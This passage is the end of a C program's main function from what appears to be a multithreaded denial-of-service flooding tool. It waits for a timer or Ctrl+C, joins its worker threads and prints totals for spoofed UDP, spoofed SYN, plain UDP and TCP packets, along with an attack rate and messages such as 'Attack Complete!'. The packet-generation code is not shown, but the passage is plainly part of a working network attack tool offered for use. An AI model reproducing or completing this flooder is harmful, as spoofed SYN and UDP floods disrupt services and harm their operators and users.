    pthread_create(&threads[thread_idx], NULL, stats_printer, NULL);
    
    // Wait for duration if specified
    if (config.duration_sec > 0) {
        sleep(config.duration_sec);
        config.running = 0;
    } else {
        // Wait indefinitely until Ctrl+C
        while (config.running) {
            sleep(1);
        }
    }
    
    // Join all threads
    printf("\n\n[*] Attack stopping, waiting for threads...\n");
    for (int i = 0; i < total_threads; i++) {
        pthread_join(threads[i], NULL);
    }
    
    // Final statistics
    struct timeval end_time;
    gettimeofday(&end_time, NULL);
    double total_elapsed = (end_time.tv_sec - config.start_time.tv_sec) + 
                          (end_time.tv_usec - config.start_time.tv_usec) / 1000000.0;
    
    uint64_t final_udp = atomic_load(&config.udp_packets);
    uint64_t final_syn = atomic_load(&config.syn_packets);
    uint64_t final_plain = atomic_load(&config.plain_packets);
    uint64_t final_tcp_d = atomic_load(&config.tcp_data_packets);
    uint64_t total_packets = final_udp + final_syn + final_plain + final_tcp_d;
    
    printf("\n[+] Attack Complete!\n");
    printf("[+] Total Time : %.2f seconds\n", total_elapsed);
    printf("[+] UDP Spoof  : %lu\n", (unsigned long)final_udp);
    printf("[+] SYN Spoof  : %lu\n", (unsigned long)final_syn);
    printf("[+] UDP Plain  : %lu\n", (unsigned long)final_plain);
    printf("[+] TCP Plain  : %lu\n", (unsigned long)final_tcp_d);
    printf("[+] Total      : %lu packets\n", (unsigned long)total_packets);
    if (total_elapsed > 0) {
        printf("[+] Avg Rate   : %.0f packets/second\n", total_packets / total_elapsed);
    }
    
    free(threads);
    free(ctxs);
    
    return 0;
}
